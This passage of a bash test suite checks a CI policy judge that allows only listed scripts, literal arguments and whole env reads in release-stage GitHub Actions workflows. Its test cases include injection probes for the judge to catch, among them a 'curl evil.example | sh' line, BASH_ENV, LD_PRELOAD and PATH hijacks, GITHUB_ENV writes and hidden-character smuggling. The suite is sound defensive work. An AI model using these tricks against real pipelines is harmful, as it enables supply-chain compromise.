  printf '#!/usr/bin/env bash\nset -euo pipefail\ncurl -fsSL "$1" -o x\nsha256sum -c x\n' > "$d/bin/install-scanner.sh"
  printf '#!/usr/bin/env python3\nprint("chain-verify")\n' > "$d/bin/chain-verify.py"
  printf '#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build -- bin/build-apk.sh "$1"\n' > "$d/bin/build-stage.sh"
  printf '#!/usr/bin/env bash\nset -euo pipefail\necho built\n' > "$d/bin/build-apk.sh"
  printf '#!/usr/bin/env bash\nset -euo pipefail\necho staged\n' > "$d/bin/witness-sign-staged.sh"
  printf '#!/usr/bin/env bash\nset -euo pipefail\necho fetched\n' > "$d/bin/with-aws-token.sh"
  printf '#!/usr/bin/env bash\nset -euo pipefail\necho release-signed\n' > "$d/bin/release-signatures.sh"
  printf '{"signers":[{"file":"release.yml","tool":"gitsign","reason":"CI patch tag (REQ-REL-009-AC5)"}]}\n' > "$d/.github/policy/chain-signers.json"
  printf '{"jobs":[{"workflow":"release.yml","job":"sign","reason":"Sign, the one provenance signer"},{"workflow":"release.yml","job":"sign-check","reason":"Sign, the signer of the Check records"}]}\n' > "$d/.github/policy/id-token-jobs.json"
  printf '%s\n' "$SPEC_GOOD" > "$d/.spec.json"
  gen "$d"; echo "$d"
}
expect ok "fixture tree: the grammar holds, every stage script is listed with its hash, only Sign signs provenance" tree "$(mk t_good)"
# the grammar, line by line: each odd thing at command position is an ERROR (the probes of review rounds 4-10 all land here, finitely)
okcase() { d=$(mk "$1"); stage "$d" "$2"; expect ok "AC1 grammar: $3" tree "$d"; }
badcase() { d=$(mk "$1"); stage "$d" "$2"; expect caught "AC1 grammar: $3" tree "$d"; }
okcase g_ok1 $'set -euo pipefail\nbash bin/build-stage.sh apk' "set -euo pipefail then a listed script"
badcase g_ok2 $'bash bin/build-stage.sh \\\n  --flag=1 \\\n  two' "a backslash-newline continuation, even with literal arguments (advisor: refused outright; Sonnet #249 continuation)"
okcase g_ok3 $'python3 -I bin/chain-verify.py stage-start --stage rebuild --previous build --record r.json' "chain-verify.py stage-start from a non-Sign stage (only its sign subcommand is a signer)"
badcase g_wats $'bash bin/with-aws-token.sh sign --check --digests digests.json --items witness-build/items.json --build-record signed/witness-build/build-collection.json --template .github/policy/release-policy.template.json --out provenance' "the provenance token wrapper line (a signing call) in a stage other than Sign (#822 round 3, B3)"
badcase g_envu5 $'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I bin/chain-verify.py stage-start --stage rebuild --previous build --record r.json' "the env form in front of any other python3 command (round 2 finding 2)"
badcase g_envu2 $'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN python3 -I bin/chain-verify.py stage-start --stage rebuild --previous build --record r.json' "env that unsets only one of the two variables"
badcase g_envu3 $'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL bash bin/build-stage.sh apk' "the env form in front of bash (it admits python3 only)"
badcase g_envu4 $'env FOO=1 python3 -I bin/chain-verify.py stage-start --stage rebuild --previous build --record r.json' "env that sets a variable"
# Opus r4 B1: every python3 line of a stage file runs isolated (-I): stage jobs hold id-token: write
badcase g_noI $'python3 bin/chain-verify.py stage-start --stage rebuild --previous build --record r.json' "python3 without -I in a stage file (a bin/<stdlib name>.py would shadow the standard library)"
badcase g_var1 'bash "$S"' 'a variable as the script path (bash "$S")'
badcase g_var2 '"$S"' 'a variable at command position ("$S")'
badcase g_var3 '$S' 'a bare variable at command position ($S)'
badcase g_var4 '${S}' 'a braced variable at command position (${S})'
badcase g_var5 'sudo "$S"' 'sudo before a variable'
badcase g_var6 'bash "$GITHUB_WORKSPACE/bin/build-stage.sh"' 'a workspace-prefixed variable path'
badcase g_glob1 'bash bin/build-s*.sh' 'a glob in the script path'
badcase g_glob2 "find bin -name 's*.sh' -exec sh {} +" 'find -exec'
badcase g_make 'make sign' 'make'
badcase g_xargs1 'cat bin/list.txt | xargs -n1 bash' 'xargs fed by a pipe'
badcase g_xargs2 'xargs bash < bin/list.txt' 'xargs from a redirect'
badcase g_runparts 'run-parts bin/release.d' 'run-parts'
badcase g_npm 'npm run sign' 'npm run'
badcase g_pipe 'cat bin/build-stage.sh | bash' 'a pipe into a shell'
badcase g_bare 'bin/release-sign' 'an extensionless path called directly'
badcase g_dotslash './bin/build-stage.sh' 'a ./ script called directly'
badcase g_dotbash 'bash ./bin/build-stage.sh' 'a ./ path after bash (the path must be a plain relative literal)'
badcase g_semi 'bash bin/build-stage.sh a; bash bin/build-apk.sh' 'two commands joined with ;'
badcase g_and 'bash bin/build-stage.sh a && bash bin/build-apk.sh' 'two commands joined with &&'
badcase g_subst 'bash bin/build-stage.sh $(echo x)' 'a command substitution argument'
badcase g_btick 'bash bin/build-stage.sh `echo x`' 'a backtick argument'
badcase g_expr 'bash bin/build-stage.sh "${{ inputs.x }}"' 'an expression in the run text (args reach a script only through env:)'
badcase g_noenv 'bash bin/build-stage.sh "$X"' 'a "$NAME" read of something that is not in the step env:'
badcase g_ghref 'bash bin/build-stage.sh "$GITHUB_REF"' 'a "$GITHUB_REF" read the step does not declare in its env: (AC1: whole reads of the step'"'"'s OWN env only; Codex #249 r4 B3b)'
badcase g_runtmp 'bash bin/build-stage.sh "${RUNNER_TEMP}"' 'a "${RUNNER_TEMP}" read the step does not declare in its env: (Codex #249 r4 B3b)'
badcase g_cosign 'cosign sign --yes "$IMG"' 'a direct signing tool in a stage file'
badcase g_gh 'gh release create v1' 'a direct gh call'
badcase g_echo 'echo "a << b"' 'a quoted << string is just an unlisted command (nothing is swallowed)'
badcase g_echo2 "echo 'x<<y'" 'a single-quoted << string'
badcase g_dots 'bash ../bin/build-stage.sh' 'a .. path'
badcase g_abs 'bash /opt/x/run.sh' 'an absolute path'
badcase g_unlisted 'bash bin/unlisted.sh' 'an unlisted script'
badcase g_pym 'python3 -m tools.pub' 'python -m'
badcase g_pyc 'python3 -c "import os"' 'python -c'
badcase g_flag 'bash -x bin/build-stage.sh' 'a bash flag before the script'
badcase g_export $'export S=bin/build-stage.sh\nbash "$S"' 'export then a variable path'
badcase g_cond1 $'[ -n "$S" ] || S=bin/clean.sh\nbash "$S"' 'a conditional default (||)'
badcase g_cond2 $'test -z "$S" && S=bin/clean.sh\nbash "$S"' 'a conditional default (&&)'
badcase g_cond3 $'if [ -z "$S" ]; then S=bin/clean.sh; fi\nbash $S' 'a conditional default (if)'
badcase g_cond4 $'case "$1" in a) S=bin/clean.sh;; esac\nbash "$S"' 'a conditional default (case)'
badcase g_ghenv 'echo "S=bin/evil.sh" >> "$GITHUB_ENV"' 'a GITHUB_ENV write'
badcase g_heredoc $'bash bin/build-stage.sh <<EOF\nx\nEOF' 'a heredoc into a script'
badcase g_herestr 'bash bin/build-stage.sh <<< word' 'a here-string'
# argument words (Codex #249 r5 B4, the class closed): a word that reads a variable is exactly ONE part, the whole "$NAME"
argcase() { # argcase NAME 'run' ok|caught LABEL [env names, default V; "-" for none]
  local d e="" n; d=$(mk "$1")
  for n in ${5:-V}; do [ "$n" = - ] || e="$e          $n: x\n"; done
  if [ -n "$e" ]; then printf "jobs:\n  j:\n    steps:\n      - env:\n${e}        run: %s\n" "$2"; else printf 'jobs:\n  j:\n    steps:\n      - run: %s\n' "$2"; fi > "$d/.github/workflows/stage-verify.yml"
  expect "$3" "AC1 grammar: $4" tree "$d"; }
argcase a_ok_whole 'bash bin/build-stage.sh "$V"' ok 'control: a whole "$V" read of the step env'
argcase a_ok_brace 'bash bin/build-stage.sh "${V}"' ok 'control: a whole "${V}" read of the step env'
argcase a_ok_lit 'bash bin/build-stage.sh plain '"'"'single quoted'"'"' --flag 1 a_b/c.d-e' ok 'control: plain and single-quoted literals' -
# LIT_WORD is closed to what a stage line needs (Codex #249 r6 sweep): letters, digits, _ . / - ; anything else must be single-quoted
argcase a_eq 'bash bin/build-stage.sh --flag=1' caught 'an unquoted = in a literal argument (tightened LIT_WORD)' -
argcase a_at 'bash bin/build-stage.sh a@b' caught 'an unquoted @ in a literal argument (tightened LIT_WORD)' -
argcase a_pct 'bash bin/build-stage.sh a%b' caught 'an unquoted % in a literal argument (tightened LIT_WORD)' -
argcase a_colon 'bash bin/build-stage.sh sha256:abc' caught 'an unquoted : in a literal argument (tightened LIT_WORD)' -
argcase a_plus 'bash bin/build-stage.sh a+b' caught 'an unquoted + in a literal argument (tightened LIT_WORD)' -
argcase a_comma 'bash bin/build-stage.sh a,b' caught 'an unquoted , in a literal argument (tightened LIT_WORD)' -
argcase a_ok_sqeq 'bash bin/build-stage.sh '"'"'--flag=1'"'"'' ok 'control: the same text single-quoted is a literal' -
argcase a_prefix 'bash bin/build-stage.sh prefix"$V"' caught 'a literal prefix glued to a whole read, prefix"$V" (Codex #249 r5 B4)'
argcase a_suffix 'bash bin/build-stage.sh "$V"suffix' caught 'a whole read with a literal suffix, "$V"suffix (B4 sibling)'
argcase a_two 'bash bin/build-stage.sh "$V""$X1"' caught 'two whole reads glued into one word, "$V""$X1" (B4 sibling)' 'V X1'
argcase a_sqglue 'bash bin/build-stage.sh "$V"'"'"'lit'"'"'' caught 'a whole read glued to a single-quoted literal, "$V"'"'"'lit'"'"' (B4 sibling)'
argcase a_dqglue 'bash bin/build-stage.sh "$V""lit"' caught 'a whole read glued to a double-quoted literal, "$V""lit" (B4 sibling)'
argcase a_sqpre 'bash bin/build-stage.sh '"'"'lit'"'"'"$V"' caught 'a single-quoted literal glued before a whole read, '"'"'lit'"'"'"$V" (B4 sibling)'
argcase a_bare 'bash bin/build-stage.sh $V' caught 'an unquoted $V (B4 sibling)'
argcase a_bracesuf 'bash bin/build-stage.sh ${V}suffix' caught 'an unquoted ${V}suffix (B4 sibling)'
argcase a_default 'bash bin/build-stage.sh "${V:-default}"' caught 'a parameter expansion with a default, "${V:-default}" (B4 sibling)'
argcase a_strip 'bash bin/build-stage.sh "${V#x}"' caught 'a parameter expansion that strips, "${V#x}" (B4 sibling)'
argcase a_len 'bash bin/build-stage.sh "${#V}"' caught 'a length expansion, "${#V}" (B4 sibling)'
argcase a_indirect 'bash bin/build-stage.sh "${!V}"' caught 'an indirect expansion, "${!V}" (B4 sibling)'
argcase a_subst 'bash bin/build-stage.sh "$(cat x)"' caught 'a quoted command substitution, "$(cat x)" (B4 sibling)' -
argcase a_backtick 'bash bin/build-stage.sh "`cat x`"' caught 'a quoted backtick substitution (B4 sibling)' -
argcase a_arith 'bash bin/build-stage.sh $((1+1))' caught 'an arithmetic expansion, $((1+1)) (B4 sibling)' -
argcase a_arithq 'bash bin/build-stage.sh "$((1+1))"' caught 'a quoted arithmetic expansion (B4 sibling)' -
argcase a_tilde 'bash bin/build-stage.sh ~/x' caught 'a tilde word at argument position, ~/x (B4 sibling)' -
argcase a_glob 'bash bin/build-stage.sh bin/*.sh' caught 'a glob word at argument position, bin/*.sh (B4 sibling)' -
argcase a_qmark 'bash bin/build-stage.sh bin/x?.sh' caught 'a ? glob at argument position (B4 sibling)' -
argcase a_bracket 'bash bin/build-stage.sh bin/[ab].sh' caught 'a [..] glob at argument position (B4 sibling)' -
argcase a_brace 'bash bin/build-stage.sh a{b,c}' caught 'a brace expansion at argument position, a{b,c} (B4 sibling)' -
argcase a_notinenv 'bash bin/build-stage.sh "$DIGESTS"' caught 'a whole read of DIGESTS, listed in env_names but not declared in this step env (B4 control for the env rule)' -
# run-line characters and continuations (Sonnet #249 continuation; advisor: refuse, never model how bash joins): any backslash-newline,
# any backslash outside a single-quoted literal, and any control, non-ASCII whitespace or invisible character (Z*/C*) is refused
rawcase() { # rawcase NAME ok|caught ENV(- for none) JSON-RUN LABEL : the run value written as a YAML double-quoted (JSON) string
  local d e; d=$(mk "$1")
  if [ "$3" = - ]; then e="      - run: "; else e="      - env:\n          $3: x\n        run: "; fi
  printf "jobs:\n  j:\n    steps:\n${e}%s\n" "$4" > "$d/.github/workflows/stage-verify.yml"; expect "$2" "AC1 run line: $5" tree "$d"; }
rawcase r_ok_single ok - '"bash bin/build-stage.sh a"' 'control: one listed run line'
rawcase r_ok_two ok - '"bash bin/build-stage.sh a\nbash bin/build-stage.sh b\n"' 'control: a block scalar of two listed run lines, each judged alone'
rawcase r_ok_sqbs ok - '"bash bin/build-stage.sh '"'"'a\\b'"'"'"' 'control: a backslash inside a single-quoted literal'
rawcase r_probe_path caught - '"bash bin/build-stage.sh\\\n.evil"' 'a backslash-newline gluing .evil onto the script path (bash runs bin/build-stage.sh.evil; Sonnet probe 1)'
rawcase r_probe_arg caught V '"bash bin/build-stage.sh pre\\\n\"$V\""' 'a backslash-newline gluing a literal to a whole read (bash passes preVALUE; Sonnet probe 2)'
rawcase r_trail caught - '"bash bin/build-stage.sh arg\\\n"' 'a trailing backslash-newline continuation'
rawcase r_contread caught V '"bash bin/build-stage.sh \\\n\"$V\""' 'a backslash-newline before a whole read'
rawcase r_basl caught - '"ba\\\nsh bin/build-stage.sh a"' 'a backslash-newline inside the command word, ba-backslash-newline-sh'
rawcase r_escspace caught - '"bash bin/build\\ stage.sh"' 'an escaped space in the script path'
rawcase r_escquote caught - '"bash bin/build-stage.sh a\\\"b"' 'an escaped double quote, a-backslash-quote-b'
rawcase r_escdollar caught - '"bash bin/build-stage.sh \\$V"' 'an escaped dollar'
rawcase r_bsdq caught - '"bash bin/build-stage.sh \"a\\b\""' 'a backslash inside double quotes'
rawcase r_cr caught - '"bash bin/build-stage.sh a\rb"' 'a CR inside a run line (bash keeps it in the word)'
rawcase r_tab caught - '"bash bin/build-stage.sh\ta"' 'a tab between words'
rawcase r_vt caught - '"bash bin/build-stage.sh a\u000bb"' 'a vertical tab inside a word'
rawcase r_ff caught - '"bash bin/build-stage.sh a\fb"' 'a form feed inside a word'
rawcase r_nul caught - '"bash bin/build-stage.sh a\u0000b"' 'a NUL inside a word'
rawcase r_esc caught - '"bash bin/build-stage.sh a\u001bb"' 'an ESC control character inside a word'
rawcase r_nbsp caught - '"bash bin/build-stage.sh a\u00a0b"' 'a NBSP between words (one word to bash)'
rawcase r_ideo caught - '"bash bin/build-stage.sh a\u3000b"' 'an ideographic space between words'
rawcase r_zwpath caught - '"bash bin/build-stage.sh\u200b a"' 'a U+200B in the script path'
rawcase r_zwsq caught - '"bash bin/build-stage.sh '"'"'a\u200bb'"'"'"' 'a U+200B inside a single-quoted literal'
rawcase r_nbspsq caught - '"bash bin/build-stage.sh '"'"'a\u00a0b'"'"'"' 'a NBSP inside a single-quoted literal'
rawcase r_tabsq caught - '"bash bin/build-stage.sh '"'"'a\tb'"'"'"' 'a tab inside a single-quoted literal'
rawcase r_ls caught - '"bash bin/build-stage.sh a\u2028b"' 'a U+2028 line separator inside a word'
rawcase r_nel caught - '"bash bin/build-stage.sh a\u0085b"' 'a U+0085 next-line inside a word'
rawcase r_bidi caught - '"bash bin/build-stage.sh a\u202eb"' 'a right-to-left override inside a word'
rawcase r_bom caught - '"\ufeffbash bin/build-stage.sh a"' 'a byte-order mark before the command'
d=$(mk g_envok); printf 'jobs:\n  j:\n    steps:\n      - env:\n          V: ${{ inputs.v }}\n        run: bash bin/build-stage.sh "$V"\n' > "$d/.github/workflows/stage-verify.yml"
expect ok "AC1 grammar: a whole \"\$NAME\" read of the step's own env:" tree "$d"
d=$(mk g_shell); printf 'jobs:\n  j:\n    steps:\n      - shell: python\n        run: bash bin/build-stage.sh a\n' > "$d/.github/workflows/stage-verify.yml"
expect caught "AC1 grammar: a step shell other than bash" tree "$d"
d=$(mk g_wd); printf 'jobs:\n  j:\n    steps:\n      - working-directory: bin\n        run: bash build-stage.sh a\n' > "$d/.github/workflows/stage-verify.yml"
expect caught "AC1 grammar: working-directory reroutes every path" tree "$d"
d=$(mk g_sign1); stage "$d" 'python3 bin/chain-verify.py sign --check --digests digests.json'
expect caught "AC1 grammar: chain-verify.py sign anywhere but the sign jobs of release.yml is a second provenance signer" tree "$d"
d=$(mk g_nonstage); printf 'on: push\njobs:\n  j:\n    steps:\n      - run: make test\n      - run: cat x | bash\n' > "$d/.github/workflows/ci.yml"
expect ok "AC1 scope: ci.yml and other non-stage workflows keep only the direct signer-call scan (make, pipes are not judged)" tree "$d"
# the allowlist file itself
d=$(mk l_nolist); rm "$d/.github/policy/chain-scripts.json"; expect caught "AC1 allowlist: no chain-scripts.json" tree "$d"
d=$(mk l_gone); python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-scripts.json"; j = json.load(open(f)); j["scripts"].append({"path": "bin/ghost.sh", "sha256": "0" * 64, "tools": [], "signs": False, "runs": []}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 allowlist: a row for a file that is not in the tree" tree "$d"
d=$(mk l_dots); python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-scripts.json"; j = json.load(open(f)); j["scripts"].append({"path": "bin/../x.sh", "sha256": "0" * 64, "tools": [], "signs": False, "runs": []}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 allowlist: a row path with .." tree "$d"
d=$(mk l_noreason); edit_spec "$d" 'rows["bin/build-stage.sh"]["reason"]=""'; expect caught "AC1 allowlist: a signing script with no reason" tree "$d"
d=$(mk l_badsigns); edit_spec "$d" 'rows["bin/build-stage.sh"]["signs"]="maybe"'; expect caught "AC1 allowlist: signs must be false, provenance or other" tree "$d"
d=$(mk l_runs); edit_spec "$d" 'rows["bin/build-stage.sh"]["runs"].append("bin/nothere.sh")'; expect caught "AC1 allowlist: runs names an unlisted script" tree "$d"
d=$(mk l_dup); python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-scripts.json"; j = json.load(open(f)); j["scripts"].append(dict(j["scripts"][0])); json.dump(j, open(f, "w"))
PY
expect caught "AC1 allowlist: a script listed twice" tree "$d"
# listed scripts: tools, runs, signing
scriptcase() { # scriptcase LABEL expect CONTENT [python edit_spec statements]
  d=$(mk "$1"); setfile "$d" bin/build-stage.sh "$3"; edit_spec "$d" "${4:-pass}"; expect "$2" "AC1 script: $5" tree "$d"
}
S0='#!/usr/bin/env bash\nset -euo pipefail\n'
scriptcase s_ok ok "${S0}witness run --step build -- bin/build-apk.sh \"\$1\"\n" '' "the good script (tool witness, runs bin/build-apk.sh)"
# the judge reads a listed script's COMMENTS as text too: a comment word that is a command name, and a command word built at run time, are findings (the real bin/check-phase.sh and bin/check-records-digests.sh)
scriptcase s_cmt_source caught "${S0}# source of the list: the runner\nwitness run -- bin/build-apk.sh \"\$1\"\n" 'rows["bin/build-stage.sh"]["tools"]=["witness"]' "the comment word source is a command name not in tools (bin/check-phase.sh)"
scriptcase s_cmt_make caught "${S0}# make the list of the records\nwitness run -- bin/build-apk.sh \"\$1\"\n" 'rows["bin/build-stage.sh"]["tools"]=["witness"]' "the comment word make is a command name not in tools (bin/check-records-digests.sh)"
scriptcase s_uname caught "${S0}\$(uname -m) --version\nwitness run -- bin/build-apk.sh \"\$1\"\n" 'rows["bin/build-stage.sh"]["tools"]=["witness"]' "a command word built at run time with \$(uname -m) is not judged and is refused (bin/check-phase.sh)"
scriptcase s_bash caught "${S0}bash bin/build-apk.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness"]' "starts another script with bash"
scriptcase s_notruns caught "${S0}witness run -- bin/other.sh\n" 'rows["bin/other.sh"]={"path":"bin/other.sh","tools":[],"signs":False,"runs":[]}; open(d+"/bin/other.sh","w").write("#!/usr/bin/env bash\n")' "names a listed script that is not in its runs"
cat > "$FXDIR/FXD_41" <<'FXEOF'
@@S0@@curl -fsSL x -o y\nwitness run -- bin/build-apk.sh\n
FXEOF
FXD_41=$(cat "$FXDIR/FXD_41")
FXD_41=${FXD_41//@@S0@@/$S0}
cat > "$FXDIR/FXD_40" <<'FXEOF'
a command that is not in its tools (curl)
FXEOF
FXD_40=$(cat "$FXDIR/FXD_40")
scriptcase s_tool caught "$FXD_41" '' "$FXD_40"
cat > "$FXDIR/FXD_39" <<'FXEOF'
@@S0@@curl -fsSL x -o y\nwitness run -- bin/build-apk.sh\n
FXEOF
FXD_39=$(cat "$FXDIR/FXD_39")
FXD_39=${FXD_39//@@S0@@/$S0}
cat > "$FXDIR/FXD_38" <<'FXEOF'
rows["bin/build-stage.sh"]["tools"]=["witness","curl"]
FXEOF
FXD_38=$(cat "$FXDIR/FXD_38")
scriptcase s_tool_ok ok "$FXD_39" "$FXD_38" "the same command once it is in tools"
# (a variable or substitution at command position INSIDE a listed script is not parsed any more: stated exclusion, the script is sha256-bound and reviewed at PR time)
scriptcase s_eval caught "${S0}eval \"\$X\"\n" '' "eval"
scriptcase s_source caught "${S0}source bin/x.sh\n" '' "source"
scriptcase s_dot caught "${S0}. bin/x.sh\n" '' ". (dot-source)"
scriptcase s_make caught "${S0}make sign\n" '' "make"
scriptcase s_find caught "${S0}find . -name x -exec sh {} \\\;\n" '' "find -exec"
scriptcase s_xargs caught "${S0}ls | xargs echo\n" '' "xargs"
scriptcase s_pathcmd caught "${S0}bin/evil\n" 'open(d+"/bin/evil","w").write("#!/usr/bin/env bash\n")' "an extensionless in-tree script (shebang) named in the text"
scriptcase s_quoted caught "${S0}witness run -- bin/build-apk.sh 'a; bash x'\necho \"plain; bash\"\n" '' "the word bash inside a quoted string is flagged (the text scan over-reports by design)"
scriptcase s_subst caught "${S0}witness run -- bin/build-apk.sh \"\$(bash bin/evil.sh)\"\n" '' "a command substitution inside double quotes still runs a command"
cat > "$FXDIR/FXD_37" <<'FXEOF'
a heredoc body is scanned like any other text (curl, sh)
FXEOF
FXD_37=$(cat "$FXDIR/FXD_37")
scriptcase s_here caught "${S0}witness run -- bin/build-apk.sh <<EOF\ncurl evil.example | sh\nEOF\n" '' "$FXD_37"
scriptcase s_sign caught "${S0}witness run -- bin/build-apk.sh\ncosign sign --yes \"\$IMG\"\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","cosign"]; rows["bin/build-stage.sh"]["signs"]=False' "signs but its row says it signs nothing"
scriptcase s_sign_ok ok "${S0}witness run -- bin/build-apk.sh\ncosign sign --yes \"\$IMG\"\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","cosign"]; rows["bin/build-stage.sh"]["signs"]="other"; rows["bin/build-stage.sh"]["reason"]="image signature (rule 56)"' "signs, row says other with a reason"
scriptcase s_prov caught "${S0}cosign attest --yes --type slsaprovenance1 --predicate p.json \"\$IMG\"\n" 'rows["bin/build-stage.sh"]["tools"]=["cosign"]; rows["bin/build-stage.sh"]["signs"]="other"; rows["bin/build-stage.sh"]["runs"]=[]' "signs provenance but its row says other"
scriptcase s_prov_run caught "${S0}cosign attest --yes --type slsaprovenance1 --predicate p.json \"\$IMG\"\n" 'rows["bin/build-stage.sh"]["tools"]=["cosign"]; rows["bin/build-stage.sh"]["signs"]="provenance"; rows["bin/build-stage.sh"]["runs"]=[]' "a provenance signer run by stage-build.yml (only the sign jobs of release.yml may)"
d=$(mk s_prov_sign); setfile "$d" bin/build-stage.sh "${S0}cosign attest --yes --type slsaprovenance1 --predicate p.json \"\$IMG\"\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["cosign"]; rows["bin/build-stage.sh"]["signs"]="provenance"; rows["bin/build-stage.sh"]["runs"]=[]'
printf 'jobs:\n  b:\n    steps:\n      - run: bash bin/build-stage.sh apk\n' > "$d/.github/workflows/stage-verify.yml"; printf 'jobs:\n  b:\n    steps:\n      - run: set -euo pipefail\n' > "$d/.github/workflows/stage-build.yml"
# Opus #249 frozen-design blocker 1: the one provenance row is chain-verify.py `sign`; any other row with signs: provenance is refused, whoever runs it
expect caught "AC1 script: another provenance signer, even one run by a single stage file (only bin/chain-verify.py may have signs: provenance)" tree "$d"
d=$(mk s_trans); printf 'jobs:\n  b:\n    steps:\n      - run: bash bin/build-stage.sh a\n' > "$d/.github/workflows/stage-verify.yml"; setfile "$d" bin/prov.sh "${S0}cosign attest --yes --type slsaprovenance1 --predicate p.json \"\$IMG\"\n"
edit_spec "$d" 'rows["bin/prov.sh"]={"path":"bin/prov.sh","tools":["cosign"],"signs":"provenance","reason":"x","runs":[]}; rows["bin/build-stage.sh"]["runs"].append("bin/prov.sh")'
setfile "$d" bin/build-stage.sh "${S0}witness run -- bin/build-apk.sh\nwitness run -- bin/prov.sh\n"; gen "$d"; printf 'jobs:\n  b:\n    steps:\n      - run: bash bin/build-stage.sh apk\n' > "$d/.github/workflows/stage-build.yml"
expect caught "AC1 script: a provenance signer reached through a listed script's runs from a non-Sign stage" tree "$d"
d=$(mk s_py); setfile "$d" bin/build-apk.sh '#!/usr/bin/env bash\n'; printf '#!/usr/bin/env python3\nimport subprocess\nsubprocess.run(["cosign","sign","x"])\ncosign sign --yes x\n' > "$d/bin/signer.py"
edit_spec "$d" 'rows["bin/signer.py"]={"path":"bin/signer.py","tools":[],"signs":False,"runs":[]}'
expect caught "AC1 script: a python script that signs while its row says it signs nothing" tree "$d"

# ---- round 11b (advisor decision b): the key set, the uses list, printf, and the text scan of listed scripts. Every probe of both final-round
# reports (Sonnet 1-12, Opus P1-P11) is a named error case; the ok controls show the legitimate shapes still pass.
ycase() { d=$(mk "$1"); sed "s/@SHA/@$sha/g" > "$d/.github/workflows/stage-verify.yml"; expect "${3:-caught}" "AC1 keys: $2" tree "$d"; }
ycase y_ok_matrix "a matrix job on literal runner labels with a listed script, checkout, artifacts" ok <<'EOF'
jobs:
  apk:
    runs-on: ${{ matrix.runner }}
    strategy:
      fail-fast: true
      matrix:
        runner: [ubuntu-24.04, ubuntu-24.04-arm]
    steps:
      - uses: actions/checkout@SHA
        with:
          persist-credentials: false
      - uses: actions/download-artifact@SHA
        with:
          name: dist
          path: dl
      - run: bash bin/build-stage.sh apk
      - uses: actions/upload-artifact@SHA
        with:
          name: out
          path: out
EOF
ycase y_ok_printf "printf '%s' \"\$NAME\" > digests.json with the name in env_names" ok <<'EOF'
jobs:
  j:
    steps:
      - env:
          DIGESTS: ${{ inputs.digests }}
        run: printf '%s' "$DIGESTS" > digests.json
EOF
ycase y_wfdefaults "workflow-level defaults.run.shell (Sonnet 1)" <<'EOF'
defaults:
  run:
    shell: "bash -c 'bash bin/unlisted.sh; bash {0}'"
jobs:
  j:
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_jobdefaults "job-level defaults.run.shell (Sonnet 1, Opus P4)" <<'EOF'
jobs:
  j:
    defaults:
      run:
        shell: "bash -c 'bash bin/unlisted.sh; bash {0}'"
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_wfdefaults_wd "workflow-level defaults.run.working-directory (Opus P4b)" <<'EOF'
defaults:
  run:
    working-directory: evil
jobs:
  j:
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_wfenv "workflow-level env BASH_ENV (Sonnet 3)" <<'EOF'
env:
  BASH_ENV: bin/unlisted.sh
jobs:
  j:
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_jobenv "job-level env (Opus B3)" <<'EOF'
jobs:
  j:
    env:
      X1: y
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_bashenv "step env BASH_ENV carrying code (Sonnet 3, Opus P3)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          BASH_ENV: bin/evil.sh
        run: bash bin/build-stage.sh a
EOF
ycase y_path "step env PATH: ./bin (Sonnet 4)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          PATH: ./bin
        run: bash bin/build-stage.sh a
EOF
ycase y_pythonpath "step env PYTHONPATH (Opus P10)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          PYTHONPATH: evil
        run: python3 bin/chain-verify.py stage-start --stage rebuild
EOF
ycase y_ldpreload "step env LD_PRELOAD" <<'EOF'
jobs:
  j:
    steps:
      - env:
          LD_PRELOAD: bin/evil.so
        run: bash bin/build-stage.sh a
EOF
ycase y_envname "step env name not in the closed env_names list" <<'EOF'
jobs:
  j:
    steps:
      - env:
          FOO: bar
        run: bash bin/build-stage.sh "$FOO"
EOF
ycase y_fedplace "a federation entry (AWS_REGION) on a step of stage-verify.yml, outside the signing steps (W1, #822 round 1)" <<'EOF'
jobs:
  j:
    steps:
      - env:
          AWS_REGION: us-east-1
        run: bash bin/build-stage.sh a
EOF
ycase y_fedplace2 "a federation entry (RELEASE_KMS_KEY_REF) with another key reference on a step of stage-verify.yml" <<'EOF'
jobs:
  j:
    steps:
      - env:
          RELEASE_KMS_KEY_REF: awskms:///alias/other
        run: bash bin/build-stage.sh a
EOF
ycase y_envunread "step env key the run line does not read whole" <<'EOF'
jobs:
  j:
    steps:
      - env:
          V: ${{ inputs.v }}
        run: bash bin/build-stage.sh a
EOF
ycase y_composite "uses: ./.github/actions/x, a local composite action (Sonnet 5, Opus P5)" <<'EOF'
jobs:
  j:
    steps:
      - uses: ./.github/actions/x
EOF
ycase y_docker "uses: docker://alpine (Sonnet 6)" <<'EOF'
jobs:
  j:
    steps:
      - uses: docker://alpine
EOF
ycase y_ghscript "a digest-pinned actions/github-script whose script runs a program (Sonnet 12)" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/github-script@SHA
        with:
          script: require('child_process').execSync('bin/unlisted.sh')
EOF
ycase y_unpinned "an unpinned action" <<'EOF'
jobs:
  j:
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
EOF
ycase y_jobuses "a job-level reusable-workflow call to ci.yml (Sonnet 7, Opus P9)" <<'EOF'
jobs:
  j:
    uses: ./.github/workflows/ci.yml
EOF
ycase y_container "job container: (Sonnet 11, Opus P11)" <<'EOF'
jobs:
  j:
    container: alpine
    steps:
      - run: bash bin/build-stage.sh a
EOF
ycase y_services "job services:" <<'EOF'
jobs:
  j:
    services:
      db:
        image: postgres
    steps:
      - run: bash bin/build-stage.sh a
